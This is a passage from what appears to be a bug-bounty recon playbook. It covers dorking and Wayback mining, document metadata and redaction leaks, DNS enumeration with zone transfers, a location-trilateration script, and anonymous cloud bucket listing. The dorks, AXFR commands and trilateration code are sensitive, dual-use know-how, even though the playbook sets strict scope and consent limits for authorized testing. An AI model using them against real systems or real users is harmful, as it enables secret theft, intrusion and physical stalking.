   - Bing: `site: ip:<addr> filetype: inbody: contains:<ext>` (`contains:` = pages linking to files of that type).
   - Yandex: `site: host: rhost:com.target.* mime:pdf inurl: title:`. Yandex often keeps pages that Google has de-indexed.
   - DuckDuckGo: unpersonalised; bangs `!gh`, `!whois`.
   - Expect: different result sets. Next: union, dedupe, save raw.
3. **Dork catalogue** (replace `T`):
   - Secrets/config: `site:T ext:env | ext:yml | ext:ini | ext:conf "password"` · `site:T ext:log "stack trace" | "exception"` · `site:T ext:sql "INSERT INTO"` · `site:T inurl:wp-config.php.bak`
   - Open dirs: `site:T intitle:"index of" (backup | db | sql | private | .git | id_rsa)`
   - Staging: `site:*.T -site:www.T` · `site:T inurl:staging | dev | test | uat | beta | sandbox` · `site:T -site:www.T filetype:log OR filetype:env`
   - Docs/API: `site:T inurl:swagger | api-docs | openapi.json | graphql` · `site:T filetype:pdf "internal" | "confidential"`
   - Panels: `site:T inurl:admin | login | dashboard | portal`
   - Target data on third-party hosts: `site:postman.com "T"` · `site:swaggerhub.com "T"` · `site:trello.com "T"` · `site:docs.google.com "T"` · `site:s3.amazonaws.com | blob.core.windows.net | storage.googleapis.com "T"` · `site:jsfiddle.net | codepen.io "api.T"` · `site:pastebin.com "T"`
   - Bing only: `ip:<origin-ip>` lists co-hosted names.
   - Expect: hits. Next: step 7.
4. **Wayback CDX enumeration** (passive): `curl -s "https://web.archive.org/cdx/search/cdx?url=T&matchType=domain&fl=original,timestamp,statuscode,mimetype,digest&collapse=urlkey&output=json" > cdx.json`.
   - Narrow with `&filter=statuscode:200`, `&filter=mimetype:application/pdf`, `&filter=original:.*\.(env|bak|old|sql|zip|tar\.gz|log|conf|config|ya?ml|json|swp)$`, and `&from=2018&to=2022`. Pass regex filters URL-encoded (`curl -sG "https://web.archive.org/cdx/search/cdx" --data-urlencode 'url=T' --data-urlencode 'matchType=domain' --data-urlencode 'filter=original:.*\.env$'`) so the shell and the URL keep `|`, `\` and `$` intact.
   - Large estates: `&showNumPages=true`, then loop `&page=N`.
   - Second sources: `gau --providers wayback,commoncrawl,otx,urlscan T`, and Common Crawl `https://index.commoncrawl.org/<CC-MAIN-YYYY-WW>-index?url=*.T&output=json`.
   - Expect: historical sensitive URLs, retired API versions, old parameter names. Next: step 7, and `unfurl keys` gives a parameter wordlist.
5. **Archived-copy retrieval.** For each interesting URL, list its distinct versions: `curl -s "https://web.archive.org/cdx/search/cdx?url=<exact-url>&fl=timestamp,digest,length&collapse=digest"`. Fetch the raw bytes, without the Wayback toolbar or rewriting, from `https://web.archive.org/web/<timestamp>id_/<url>`. Save each version into its own directory. Expect: the original content even if it now 404s. Next: run the secret regex catalogue (previous playbook, step 8).
6. **Archived JS / robots diffing.** Pull every distinct digest of the main bundle(s) and of `robots.txt`, then `js-beautify` each and `diff -u v1.js v2.js | grep '^[-+]' | grep -E '/api/|admin|internal|flag|key|token'`. Expect: routes, feature flags and keys removed in later builds, and retired Disallow paths. Next: request those routes live as A/B. Removed from the frontend does not mean removed from the backend.
7. **Live re-check** (active, operator-launched): `jq -r '.[1:][]|.[0]' cdx.json | sort -u | httpx -silent -rl 5 -mc 200,401,403 -status-code -content-length -o live-recheck.txt`. Expect: some archived sensitive URLs are still 200. Next: confirm the content type and first bytes. A 200 with sensitive content is the finding; 401/403 → [403-and-401-bypasses.md](../../../methodology/cards/vuln/403-and-401-bypasses.md).
8. **Archive-only secret.** The URL is now 404 but the archived copy holds a key. Check whether the same key appears in the current live deploy (current bundle or config response). If it does, report it as a live leak. If it does not, report a historical exposure only if the program accepts that, and say so honestly. Do not test the key to find out whether it still works.
**Oracle:** the live in-scope URL returns the sensitive bytes on a clean-context replay (hash recorded), together with the archive or dork provenance (CDX row / search screenshot with timestamp). Negative control: a random sibling path returns the baseline 404. An archive-only artefact is a lead, not a finding, unless its content is shown to be live.
**Floor:** never solve or bypass CAPTCHAs, and never rotate proxies or IPs to beat a search engine's rate limits. Use official APIs or slow down. Accounts or workspaces found on third-party SaaS (Postman, Trello) are not yours: read only what is publicly rendered, never log in with leaked creds, report. Never bulk-download document corpora that contain personal data (see the next playbook). Archive fetches are passive. Live re-checks count against the rate cap.
**Bypasses / variants:**
- `collapse=digest` on one URL shows every content change.
- `matchType=prefix` on `T/api/` maps old API trees.
- urlscan.io `https://urlscan.io/api/v1/search/?q=domain:T` holds DOM snapshots and redirect chains of scanned pages, often including staging links.
- Re-run the same dork with `-site:www.T` on Bing and Yandex for content Google removed under DMCA.
- Bing `site:blob.core.windows.net "T"` / `site:sharepoint.com "T"` find public shares, which feed the cloud storage bucket playbook.
**Related:** [external-recon-methodology.md](../../../methodology/cards/recon/external-recon-methodology.md) · [reconnaissance-and-threat-intelligence-apis.md](../../../methodology/cards/recon/reconnaissance-and-threat-intelligence-apis.md) · [github-leaked-secrets.md](../../../methodology/cards/recon/github-leaked-secrets.md) · [git.md](../../../methodology/cards/tech/git.md) · [uncovering-cloudflare.md](../../../methodology/cards/tech/uncovering-cloudflare.md) · [swagger-openapi-ui.md](../../../methodology/cards/tech/swagger-openapi-ui.md) · skills `web2-recon`, `offensive-osint`, `osint-methodology`, `info-and-document-disclosure`, `bb-js-drift-check`
**Sources:** https://3bdo-fathi.github.io/posts/osint-techniques-chapter-3/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-2-information-gathering/ · https://3bdo-fathi.github.io/posts/htb-academy-part-3-information-gathering-web-edition/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-5-web-hacking-reconnaissance/

---

<a id="document-metadata-redaction-leaks"></a>
## Document metadata & redaction leaks
**Fire when you see:** public PDF/DOCX/XLSX/PPTX on in-scope hosts; app features that generate documents (statement/invoice/report export, "download as PDF", "share redacted copy", masked fields such as `****1234` shown to a lower role); images, PDFs or videos that users upload and the app re-serves (avatars, attachments, listings); `Producer`/`Creator` strings naming a report generator.
**Why it matters / ceiling:** public-document metadata gives recon: username format, internal hosts and UNC paths, software versions. Alone it is usually Informational. The reportable ceiling is in-app:
- a "redacted" export that still holds the masked data in its text layer or a previous revision, which crosses roles;
- uploaded media re-served with the uploader's GPS or device serial;
- hidden sheets or pivot caches in exported spreadsheets that carry rows the viewer's role should not see.
**Test steps:**
1. **P0 precondition.** Two sources. (a) Public documents on scoped hosts. (b) In-app documents generated for controlled A and B. Seed A's account with unique canary values, for example a name `BBCANARY-A-7f3e` and a fake address, so that recovered text proves the leak without touching real data.
2. **Harvest public docs.**
   - Find them: `site:T filetype:pdf OR filetype:docx OR filetype:xlsx OR filetype:pptx` plus CDX `&filter=mimetype:application/pdf`. See the dorking playbook.
   - Download into a fresh, empty `recon/docs-<date>/raw/` and record `sha256sum * > manifest.txt`.
   - FOCA/metagoofil automate this. Keep the volume bounded.
   - Expect: a document set. Next: step 3.
3. **Metadata dump.** `exiftool -a -u -g1 -s -csv -r raw/ > meta.csv`, then focus on `-Author -Creator -LastModifiedBy -Producer -CreatorTool -Company -Manager -Template -HyperlinkBase -XMP-xmpMM:History* -XMP-xmpMM:DocumentID`. Expect: a username convention (`jdoe`, `j.doe`, `CORP\jdoe`), software and exact version, template paths. Next: the Producer string fingerprints the server-side renderer ([server-side-xss-dynamic-pdf.md](../../../methodology/cards/vuln/server-side-xss-dynamic-pdf.md)). Internal hostnames go to the SSRF target list.
4. **Office XML deep read.** This goes beyond the external-recon one-liner. Start with `unzip -o -q f.docx -d x/`.
   - UNC/template paths: `grep -rhoE '(\\\\[^"<]+|file:///[^"<]+|https?://[^"<]*(sharepoint|intranet|corp|internal)[^"<]*)' x/`.
   - Comments `x/word/comments.xml`; tracked deletions `grep -c '<w:del ' x/word/document.xml`; `docProps/custom.xml`; `customXml/`.
   - XLSX: hidden sheets `grep -o 'state="\(hidden\|veryHidden\)"' x/xl/workbook.xml`; external links `x/xl/externalLinks/_rels/*.rels` (internal file paths); **pivot caches `x/xl/pivotCache/pivotCacheRecords*.xml`, which keep the source rows even after the source sheet was deleted**.
   - PPTX: speaker notes in `x/ppt/notesSlides/`.
   - Expect: content the viewer was not meant to see. Next: in-app exports (step 6).
5. **PDF structure.**
   - `pdfid f.pdf`: more than one `%%EOF`/`startxref` means incremental saves. `/JS`, `/OpenAction` mean active content, so do not open it in a viewer.
   - Text and objects: `pdftotext -layout f.pdf -`, `pdf-parser --search <term> f.pdf`, `pdfdetach -list f.pdf`. `pdfimages -list f.pdf` shows thumbnails and images under black boxes.
   - Revision recovery: `grep -abo '%%EOF' f.pdf` gives each offset. Then `head -c <offset+5> f.pdf > rev1.pdf && pdftotext -layout rev1.pdf -`.
   - Expect: earlier text, attachments, thumbnails.
6. **Redaction / masking test across roles** (the reportable path).
   - As A, generate the masked/redacted artefact that a lower role (B) or an external share receives. Download it as B, or as the share recipient.
   - Run `pdftotext -layout`, `pdf-parser --search BBCANARY`, step 5's revision cut, and for XLSX/DOCX step 4. Check for unapplied `/Subtype /Redact` annotations versus vector black rectangles (`re f` drawn over live text).
   - Expect: A's canary or the full unmasked value appears in the text layer, a prior revision, XMP, alt text or a hidden sheet. Next: one-variable proof (masked view vs extracted text).
7. **Upload re-serve metadata.**
   - Craft your own test image with fake values: `exiftool -GPSLatitude=0.123456 -GPSLatitudeRef=N -GPSLongitude=0.654321 -GPSLongitudeRef=E -Make=BBTest -Model=MARKER-A -SerialNumber=BBMARK123 -Artist=bbmarker t.jpg`. Upload as A.
   - Fetch every served variant (original, resized, thumbnail, CDN URL) as B and logged out: `exiftool -a -u -g1 served.jpg | grep -E 'GPS|BBTest|MARKER|BBMARK'`.
   - Repeat for PDF/DOCX (`unzip -p f.docx docProps/core.xml`) and MP4 (`ffprobe -v quiet -show_format -show_streams v.mp4 | grep -i -E 'location|make|model|com.apple'`).
   - Expect: the marker tags survive. Next: report as metadata-not-stripped. Severity depends on who can fetch the file; usually Low.
**Oracle:**
- Public document: a clean-context GET of the in-scope URL returns the file (hash matches) and `exiftool -<Tag>` prints the field.
- Redaction: B's download contains A's canary in `pdftotext` output while B's UI shows it masked. Negative control: a field the app truly rasterises or omits never appears.
- Upload: the served copy carries `BBMARK123`. Negative control: the same image uploaded after `exiftool -all=` carries nothing.
**Floor:**
- Use only your own test media, with fake coordinates (Null Island area). Never pull GPS from other users' uploads; that locates real people.
- Do not catalogue employee names beyond deriving the username *format*. Never use harvested usernames for spraying or login attempts.
- Open untrusted documents in a sandbox VM. Never open a PDF that contains JS in a viewer that runs it. Use `-I` for Python parsers and keep downloads in their own directory.
- If a public document holds third-party PII, capture one redacted record and stop.
**Bypasses / variants:**
- Export formats differ: CSV/XLSX exports often skip the masking that the PDF applies.
- "Print view" HTML holds the full value in a `data-` attribute.
- Thumbnails and preview images are generated before redaction.
- Image derivatives: the original is stripped but the `/original/` CDN path is not.
- Email attachments the app sends to your controlled inbox.
- `docProps/app.xml` `TotalTime`/`Company` give subsidiary seeds.
**Related:** [external-recon-methodology.md](../../../methodology/cards/recon/external-recon-methodology.md) · [file-upload.md](../../../methodology/cards/vuln/file-upload.md) · [pdf-injection.md](../../../methodology/cards/vuln/pdf-injection.md) · [server-side-xss-dynamic-pdf.md](../../../methodology/cards/vuln/server-side-xss-dynamic-pdf.md) · [idor.md](../../../methodology/cards/vuln/idor.md) · [web-api-pentesting.md](../../../methodology/cards/vuln/web-api-pentesting.md) · skills `info-and-document-disclosure`, `pdf-injection`, `file-upload`, `osint-methodology`, `evidence-hygiene`
**Sources:** https://3bdo-fathi.github.io/posts/osint-techniques-chapter-13/ · https://3bdo-fathi.github.io/posts/osint-techniques-chapter-14/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-21-information-disclosure/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-3-configuration-and-deployment-management/

---

<a id="dns-record-intelligence"></a>
## DNS record intelligence
**Fire when you see:** a new apex or subdomain in scope; TXT records with `*-verification=`/`*-site-verification=`/`MS=`; SPF `include:`/`ip4:`; `_dmarc` `rua=`; NS records on the target's own hosts (AXFR candidate); DNSSEC enabled (NSEC walk); brute-force results that look too good (wildcard); public names resolving to RFC1918 addresses.
**Why it matters / ceiling:** DNS is the inventory of the estate. It shows SaaS tenants (each a separate login and signup surface), owned netblocks, mail and identity providers, and non-HTTP service hosts. Most of it is leads. Direct findings are rare and modest: an open AXFR or NSEC walk on an in-scope nameserver (full zone), internal IPs in public DNS (Informational), and dangling records (handed to the takeover card, where the real ceiling is).
**Test steps:**
1. **P0 precondition.** List the scoped apexes. Queries to public resolvers are passive. AXFR and NSEC walks hit the target's nameservers (active, operator-fired). Netblocks found here are **not** in scope until the program says so.
2. **Full record pull:**
   - `for t in A AAAA CNAME MX NS TXT SOA CAA SRV HTTPS DS DNSKEY; do echo "== $t"; dig +noall +answer "$D" $t; done | tee dns-$D.txt`
   - Plus `dig +short TXT _dmarc.$D`, `dig +short TXT _mta-sts.$D`, `dig +short TXT default._bimi.$D`.
   - DKIM selectors: `for s in google selector1 selector2 k1 s1 s2 mandrill default dkim mail; do dig +short TXT $s._domainkey.$D; done`. `selector1/2` = Microsoft 365, `k1` = Mailchimp, `s1/s2` = SendGrid.
   - Expect: the raw record set. Next: steps 3-5.
3. **TXT tokens → SaaS tenant table.**
   - `MS=ms…` → Microsoft 365. Tenant ID from `https://login.microsoftonline.com/$D/.well-known/openid-configuration`; Managed vs Federated (and the ADFS host) from `https://login.microsoftonline.com/getuserrealm.srf?login=x@$D&xml=1`.
   - `atlassian-domain-verification` → `<org>.atlassian.net` (public service-desk signup, public Confluence spaces).
   - GitHub verified-domain TXT confirms a *candidate* org name (it cannot be listed from the apex, so guess the org from site links first): `dig +short TXT _gh-<ORG>-o.$D` (current naming) (verify) and the legacy `dig +short TXT _github-challenge-<ORG>.$D`. A hit ties that org to the target for repo secret scanning.
   - `google-site-verification` → Google Workspace and Search Console.
   - Also `docusign=`, `adobe-idp-site-verification`, `facebook-domain-verification`, `apple-domain-verification`, `stripe-verification`, `zoom`/`webex` (`cisco-ci-domain-verification`), `dropbox-domain-verification`, `knowbe4-site-verification` (phishing-sim vendor: don't send mail).
   - Expect: a tenant list. Next: check each tenant for open signup or public content under program rules, using controlled accounts.
4. **SPF walk.**
   - Expand includes recursively: `spf(){ dig +short TXT "$1" | tr -d '"' | grep -o 'v=spf1.*' ; }; spf $D` → for each `include:X` run `spf X`; stop at 10 lookups.
   - Providers: `_spf.google.com`, `spf.protection.outlook.com`, `sendgrid.net`, `mailgun.org`, `amazonses.com`, `servers.mcsv.net`, `_spf.salesforce.com`, `mktomail.com`, `mail.zendesk.com`. Each one names a platform that sends mail for the target and often hosts a target portal (Zendesk help centre, Salesforce community).
   - `ip4:`/`ip6:` blocks: run `whois -h whois.cymru.com " -v <ip>"`. A target-owned ASN gives candidate netblocks (scope-check them). A provider ASN gives nothing.
   - `~all`/`?all`/`+all` and lookup counts are email-spoofing posture. They are not reportable alone in most programs; record them in the coverage row only.
5. **Other records.**
   - DMARC `rua=`/`ruf=` names the report processor or an internal mailbox. `p=none` is posture only.
   - CAA `issue`/`issuewild` names the allowed CAs, so you know which CT logs and CAs to watch; `iodef` gives a security contact.
   - SOA MNAME is the primary NS. Self-hosted means a likely AXFR target; RNAME is the hostmaster mailbox.
   - SRV: `_autodiscover._tcp`, `_sip._tls`, `_sipfederationtls._tcp`, `_ldap._tcp`, `_kerberos._tcp`, `_xmpp-server._tcp`, `_caldav._tcp`, `_matrix._tcp`. These name non-HTTP service hosts that HTTP-only recon misses.
6. **Wildcard gate.** `for i in 1 2 3; do dig +short "$(openssl rand -hex 6).$D"; done`, and the same per sub-level (`*.dev.$D`). Answers mean a wildcard: record its IP/CNAME, then filter brute results (`puredns resolve subs.txt -r resolvers.txt` or `dnsx -l subs.txt -wd $D`). A wildcard CNAME pointing at a provider means a takeover check ([domain-subdomain-takeover.md](../../../methodology/cards/vuln/domain-subdomain-takeover.md)).
7. **Resolver and authoritative diff.**
   - `for r in 1.1.1.1 8.8.8.8 9.9.9.9 208.67.222.222; do echo "$r $(dig +short @$r $H | sort | tr '\n' ' ')"; done` versus `dig +short @$(dig +short NS $D | head -1) $H`.
   - Divergence points to GeoDNS, split-horizon or stale records. Each distinct IP is an origin candidate ([uncovering-cloudflare.md](../../../methodology/cards/tech/uncovering-cloudflare.md)).
   - A public answer in `10.x`/`172.16-31.x`/`192.168.x` is an internal-naming leak (Informational) and seeds the SSRF/rebinding target list.
8. **Zone transfer** (operator-fired, target-owned NS only).
   - `for ns in $(dig +short NS $D); do dig axfr "$D" @"$ns" | tee "axfr-$ns.txt"; done`. Repeat for delegated sub-zones (`dig +short NS dev.$D`) and for each NS's IPv6 address.
   - Expect: `Transfer failed.`, or a dump ending in `;; XFR size: N records`.
   - If DNSSEC uses NSEC rather than NSEC3 (`dig +dnssec nonexistent.$D` shows `NSEC`), the zone is walkable: `ldns-walk @$ns $D`.
   - Next: diff against known subdomains. Net-new internal names feed the next recon pass.
**Oracle:** DNS answers are replayable. The validator re-runs the exact `dig` against two independent resolvers (or the named NS for AXFR) and gets the same record set, or the same `XFR size`. Negative control: a random label returns NXDOMAIN (or, under a wildcard, only the wildcard answer). Tenant claims are proven by the public tenant endpoint's response, not by the TXT record alone.
**Floor:**
- AXFR and NSEC walks only against nameservers the target operates and the program scopes. Never brute-force third-party DNS providers at volume.
- SPF/ASN netblocks are leads until the program confirms them.
- `p=none` or a soft SPF is never permission to spoof mail to staff; social engineering is out.
- SaaS tenants are third-party platforms: test only the target's tenant, within the program's rules, using controlled accounts.
- WHOIS registrant personal data is PII. Use only the organisation pivot.
**Bypasses / variants:**
- `dig ANY` is often refused (RFC 8482), so query types one by one.
- `dig axfr` always runs over TCP, so a timeout (rather than `Transfer failed.`) usually means TCP/53 is filtered, not refused. Try each NS's other address family. Some servers that refuse AXFR answer `dig ixfr=<old-serial> $D @$ns` with a full zone (verify).
- Secondary or hidden masters named in SOA, or `NOTIFY` targets, may allow AXFR when the primary refuses.
- Cert SANs (CT) and `HTTPS`/`SVCB` records reveal alt endpoints.
- PTR sweep on target-owned blocks the program has confirmed in scope (step 4 leads are not enough), rate-capped: `prips <cidr> | dnsx -ptr -resp-only -rl 10`.
- `_gh-<org>-o` / `_github-challenge-<org>`, `_gitlab-pages-verification-code` and `_amazonses` TXT records name the dev platforms in use.
**Related:** [external-recon-methodology.md](../../../methodology/cards/recon/external-recon-methodology.md) · [domain-subdomain-takeover.md](../../../methodology/cards/vuln/domain-subdomain-takeover.md) · [uncovering-cloudflare.md](../../../methodology/cards/tech/uncovering-cloudflare.md) · [reconnaissance-and-threat-intelligence-apis.md](../../../methodology/cards/recon/reconnaissance-and-threat-intelligence-apis.md) · [jira.md](../../../methodology/cards/tech/jira.md) · [salesforce.md](../../../methodology/cards/tech/salesforce.md) · [microsoft-sharepoint.md](../../../methodology/cards/tech/microsoft-sharepoint.md) · skills `web2-recon`, `subdomain`, `m365-entra-attack`, `okta-attack`, `tech-saas-devtools`, `enterprise-vpn-attack`
**Sources:** https://3bdo-fathi.github.io/posts/osint-techniques-chapter-16/ · https://3bdo-fathi.github.io/posts/osint-techniques-chapter-17/ · https://3bdo-fathi.github.io/posts/building-recon-dns-enumeration-framework/ · https://3bdo-fathi.github.io/posts/htb-academy-part-3-information-gathering-web-edition/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-2-information-gathering/

---

<a id="location-distance-oracle"></a>
## Location / distance oracle
**Fire when you see:** "nearby"/"people near you"/"X km away"/driver or courier tracking/match radius/geofence features; JSON fields `distance`, `dist`, `distance_km`, `distance_meters`, `exact_distance_meters`, `lat`/`lng`/`lon`/`latitude`/`longitude`, `geo`, `coordinates`, `geohash`, `h3`, `s2CellId`, `bearing`, `eta`; request params `lat=&lng=`, `radius=`, `sort=distance`; mobile-only "nearby" endpoints.
**Why it matters / ceiling:** a server that returns precise distances or raw coordinates lets an attacker locate another user to within metres, by trilateration or by boundary bisection. This is physical-safety impact. It is higher when it defeats a "hide my location"/incognito/block setting. Prove it only between your own two accounts.
**Test steps:**
1. **P0 precondition.** Controlled A (attacker) and B (victim), both able to see each other in the feature. Set B to a known, non-sensitive location: a public landmark, set via the profile API, client lat/lon, or `adb emu geo fix <lon> <lat>` on an emulator. Record B's ground truth. Next: step 2.
2. **Capture the raw API** (web: Chrome network log → HAR, Floor §1.7; mobile: the operator's own device through the TLS-interception playbook): `jq -r 'paths(scalars) as $p | [($p|map(tostring)|join(".")), getpath($p)] | @tsv' resp.json | grep -iE 'dist|lat|lng|lon|geo|coord|h3|s2|eta|bearing'`. Compare with the UI. Expect: the UI shows "2 km" while the JSON holds `2347.18` or B's `lat/lng`. Next: step 3. If coordinates are raw, the oracle has already fired, so jump to the Oracle.
3. **Precision assessment.** Lat/lon decimals: 4 ≈ 11 m, 5 ≈ 1.1 m. Distance resolution: metres vs km buckets. Geohash: 7 chars ≈ 150 m, 8 ≈ 38 m. Expect: the granularity. Next: fine values go to step 5; bucketed or rounded values go to step 6.
4. **Vantage control.** Find how A's origin is set: query params `lat/lng`, a body `location`, headers (`X-Geo`, `X-Lat`), A's stored profile location (update via A's own profile API), or the emulator GPS. Change A's origin by ~1 km and re-query. Expect: B's distance changes accordingly. No control means only B's static value can leak (still step 2/3).
5. **Trilateration** from three non-collinear vantage points 1-5 km apart (one request each):
   ```python
   # tri.py  usage: python3 -I tri.py lat1 lon1 d1 lat2 lon2 d2 lat3 lon3 d3   (d in metres)
   import sys,math
   v=list(map(float,sys.argv[1:]));P=[v[i:i+3] for i in (0,3,6)]
   la0,lo0=P[0][0],P[0][1];k=111320.0;kx=k*math.cos(math.radians(la0))
   (x1,y1,r1),(x2,y2,r2),(x3,y3,r3)=[((p[1]-lo0)*kx,(p[0]-la0)*k,p[2]) for p in P]
   A=2*(x2-x1);B=2*(y2-y1);C=r1*r1-r2*r2-x1*x1+x2*x2-y1*y1+y2*y2
   D=2*(x3-x2);E=2*(y3-y2);F=r2*r2-r3*r3-x2*x2+x3*x3-y2*y2+y3*y3
   det=A*E-B*D;x=(C*E-B*F)/det;y=(A*F-C*D)/det
   print(la0+y/k, lo0+x/kx)
   ```
   Expect: the estimate lands within N metres of B's ground truth. Next: record the error distance; that is the severity driver.
6. **Rounded or bucketed distances: boundary bisection.** Move A in small steps along a line (bounded, e.g. ≤ 30 requests) until B's bucket flips ("1 km" → "2 km"). The flip point lies on a circle of the bucket radius around B. Take three flip points (three lines), then run `tri.py` with d = bucket radius. Expect: a fix at sub-bucket accuracy. Rounding applied *after* an exact computation is not a defence.
7. **Indirect oracles.**
   - Results sorted by exact distance even though values are hidden: bisect by moving A.
   - `radius=` filter includes or excludes B: binary-search the radius from a fixed origin.
   - B's geohash, H3 or S2 cell in the payload.
   - B's `last_location`/`lat` on a profile or object endpoint ([idor.md](../../../methodology/cards/vuln/idor.md) adjacent).
   - Live ETA/bearing on courier apps.
   - GraphQL: select `distance`/`location` fields the UI never asks for ([graphql.md](../../../methodology/cards/vuln/graphql.md)).
8. **Privacy-control bypass.** B turns on "hide distance"/incognito/"show only to matches", or blocks A. Re-run steps 2-7 as A. Expect: the location is still derivable. This bypass is the high-severity variant. Next: report with both states.
**Oracle:** the validator replays the three (or flip-point) requests as A with the recorded vantage coordinates. The computed position of B falls within the stated error radius of B's recorded ground truth. Negative controls: move B by ≥ 2 km and the estimate follows; enable B's hide setting (if the app honours it) and the data disappears; a non-existent user ID returns nothing.
**Floor:**
- B is always your own account. Never trilaterate, bisect or log the distance of any real user, even when they appear in the same "nearby" list.
- Redact other users' entries from evidence. One response shape proves the field exists.
- Spoof GPS only for your own accounts. Keep query counts bounded and do not evade rate limits.
- Do not set B at your home address; use a public landmark.
- The source's people-locating case (dating apps) is reference-only.
**Bypasses / variants:**
- Mobile API vs web API parity: the mobile endpoint often returns raw values.
- Older API versions (`/v1/` vs `/v3/`).
- `units=m`, `precision=`, `debug=true` params.
- Negative or zero `radius`.
- WebSocket presence or position frames ([websocket-attacks.md](../../../methodology/cards/vuln/websocket-attacks.md)).
- Push-notification payloads ("B is 300 m away").
- Shared trip or tracking links with long-lived tokens.
- Photo EXIF on B's uploads (previous playbook).
**Related:** [web-api-pentesting.md](../../../methodology/cards/vuln/web-api-pentesting.md) · [idor.md](../../../methodology/cards/vuln/idor.md) · [graphql.md](../../../methodology/cards/vuln/graphql.md) · [rate-limit-bypass.md](../../../methodology/cards/vuln/rate-limit-bypass.md) · [websocket-attacks.md](../../../methodology/cards/vuln/websocket-attacks.md) · skills `apk-redteam-pipeline`, `idor`, `graphql`, `rate-limit-bypass`, `business-logic`
**Sources:** https://3bdo-fathi.github.io/posts/osint-techniques-chapter-21/ · https://3bdo-fathi.github.io/posts/osint-techniques-chapter-12/

---

<a id="cloud-storage-bucket-acls"></a>
## Cloud storage bucket ACLs
**Fire when you see:** `*.s3.amazonaws.com`, `s3.<region>.amazonaws.com/<b>`, `*.s3-website-*`, `*.blob.core.windows.net`, `storage.googleapis.com/<b>`, `*.storage.googleapis.com`, `firebasestorage.googleapis.com/v0/b/<proj>.appspot.com` (newer projects: `<proj>.firebasestorage.app`) (verify), `*.digitaloceanspaces.com`, `*.r2.dev` in HTML/JS/API/CNAMEs; headers `Server: AmazonS3`, `x-amz-bucket-region`, `x-amz-request-id`, `x-ms-request-id`, `x-goog-generation`; bodies `<Code>AccessDenied</Code>`, `NoSuchKey`, `<ListBucketResult`, `<EnumerationResults`; Azure SAS params (`sv=…&sp=…&se=…&sig=`) in JS; pre-signed URLs in API responses (WSTG-CONF-11).
**Why it matters / ceiling:**
- Anonymous **write** to a bucket that serves the app's JS/CSS means script execution for every user (supply chain). This is the top of the ladder; prove it from the ACL/policy, and with a marker object only where the program authorises write proofs (step 8).
- Anonymous **list/read** of user uploads, exports or backups means PII or secrets exposure.
- A readable ACL or policy is a smaller finding.
- Bucket existence alone is nothing.
**Test steps:**
1. **P0 precondition.** Tie the bucket to the target: it is referenced by an in-scope page or API, or it is the CNAME target of an in-scope name. Confirm the program counts that bucket (some scope only the web app). Names from wordlist permutations (`cloud_enum`) are unowned until proven otherwise. Do not test them.
2. **Discover** from collected artefacts: `rg -o --no-filename '[a-z0-9.-]+\.s3[.-]([a-z0-9-]+\.)?amazonaws\.com|s3[.-]([a-z0-9-]+\.)?amazonaws\.com/[a-z0-9.-]+|[a-z0-9]+\.blob\.core\.windows\.net(/[a-z0-9$-]+)?|storage\.googleapis\.com/[a-z0-9._-]+|[a-z0-9._-]+\.storage\.googleapis\.com|[a-z0-9-]+\.appspot\.com|[a-z0-9.-]+\.digitaloceanspaces\.com' recon/ | sort -u`, plus `dig +short CNAME` on every in-scope name. Next: step 3 per bucket.
3. **Existence / region:** `curl -sI https://<b>.s3.amazonaws.com/ | grep -iE 'x-amz-bucket-region|^HTTP'`. A HEAD has no body, so read the error code with `curl -s https://<b>.s3.amazonaws.com/ | grep -o '<Code>[A-Za-z]*</Code>'`. 403 `AccessDenied` means it exists, 404 `NoSuchBucket` means it is gone (dangling CNAME, so go to [domain-subdomain-takeover.md](../../../methodology/cards/vuln/domain-subdomain-takeover.md)), 200 means it is listable.
4. **Anonymous list** (capped at 5 keys):
   - S3: `curl -s "https://<b>.s3.amazonaws.com/?list-type=2&max-keys=5"` or `aws s3api list-objects-v2 --bucket <b> --max-items 5 --no-sign-request`.
   - Azure: `curl -s "https://<acct>.blob.core.windows.net/<container>?restype=container&comp=list&maxresults=5"` (try `$web` and names seen in URLs).
   - GCS: `curl -s "https://storage.googleapis.com/storage/v1/b/<b>/o?maxResults=5"`.
   - Firebase: `curl -s "https://firebasestorage.googleapis.com/v0/b/<proj>.appspot.com/o?maxResults=5"` (cap param (verify); if it is ignored, save only the first 5 `items` and discard the rest).
   - Expect: `<ListBucketResult>`/`<EnumerationResults>`/`"items"` means public list; `AccessDenied` means not. Next: step 5 either way.
5. **Anonymous read** (listing can be denied while objects are public). `curl -sI` (HEAD only) on paths inferred from the app (`exports/`, `invoices/`, `backups/`, `uploads/<id>/`, keys seen in pre-signed URLs with the signature stripped). Expect: 200 with size/type on a non-public-by-design object. Next: GET exactly one object, choosing a non-PII one if possible.
6. **ACL / policy readability and "any authenticated principal".**
   - `aws s3api get-bucket-acl --bucket <b> --no-sign-request` and `aws s3api get-bucket-policy --bucket <b> --no-sign-request`. A readable ACL (READ_ACP) shows grants to `AllUsers`/`AuthenticatedUsers`, including WRITE. **This proves writability without writing.**
   - Re-run steps 4-5 signed with the operator's own, unrelated cloud account (`--profile own-unrelated`; `gcloud storage ls gs://<b>` as your own identity). Signed succeeds where unsigned failed means the legacy `AuthenticatedUsers`/`allAuthenticatedUsers` grant, i.e. every cloud customer.
7. **Leaked SAS / pre-signed scope (no use).** Decode the params only. Azure SAS: `sp=` permissions (`r w d l a c`…), `se=` expiry, and scope. A service SAS carries `sr=` (`b` blob, `c` container, `d` directory); an account SAS carries `ss=` services (`b f q t`) and `srt=` resource types (`s` service, `c` container, `o` object). S3 pre-signed: `X-Amz-Expires` (max 604800 s), key path. Expect: over-broad scope, such as `sp=rwdl`, `se=2099`, or an account SAS with `ss=bfqt&srt=sco`. Next: report from the decoded scope. Do not exercise the write, delete or list permissions.
